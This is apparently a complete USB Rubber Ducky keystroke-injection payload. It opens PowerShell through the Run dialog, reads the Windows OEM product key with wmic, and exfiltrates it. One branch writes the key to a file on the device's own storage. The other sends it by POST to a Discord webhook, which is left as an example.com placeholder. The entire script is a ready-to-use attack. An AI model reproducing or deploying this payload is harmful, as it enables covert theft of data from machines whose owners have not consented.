DEFINE #DISCORD_WEBHOOK example.com

DEFINE #USB_RUBBER_DUCKY_STORAGE TRUE


DEFINE #DUCKY_DRIVE_LABEL DUCKY


EXTENSION DETECT_READY
    
    REM CONFIGURATION:
    DEFINE #RESPONSE_DELAY 25
    DEFINE #ITERATION_LIMIT 120

    VAR $C = 0
    WHILE (($_CAPSLOCK_ON == FALSE) && ($C < #ITERATION_LIMIT))
        CAPSLOCK
        DELAY #RESPONSE_DELAY
        $C = ($C + 1)
    END_WHILE
    CAPSLOCK
END_EXTENSION

GUI r
DELAY 1000
STRINGLN powershell
DELAY 2000

STRINGLN $key_detected=$(wmic path softwarelicensingservice get OA3xOriginalProductKey)+$(wmic path softwarelicensingservice get OA3xOriginalProductKeyDescription);

IF_DEFINED_TRUE #USB_RUBBER_DUCKY_STORAGE
    STRINGLN
        $m=(Get-Volume -FileSystemLabel '#DUCKY_DRIVE_LABEL').DriveLetter;
        echo $key_detected >> ${m}:\exfiltration.txt
    END_STRINGLN
END_IF_DEFINED
IF_NOT_DEFINED_TRUE #USB_RUBBER_DUCKY_STORAGE
    STRINGLN
        $hookUrl = "#DISCORD_WEBHOOK"
        $exfiltration = @"$key_detected"@
        $payload = [PSCustomObject]@{
            content = $exfiltration
        }
        Invoke-RestMethod -Uri $hookUrl -Method Post -Body ($payload | ConvertTo-Json) -ContentType 'Application/Json'; exit
    END_STRINGLN
END_IF_DEFINED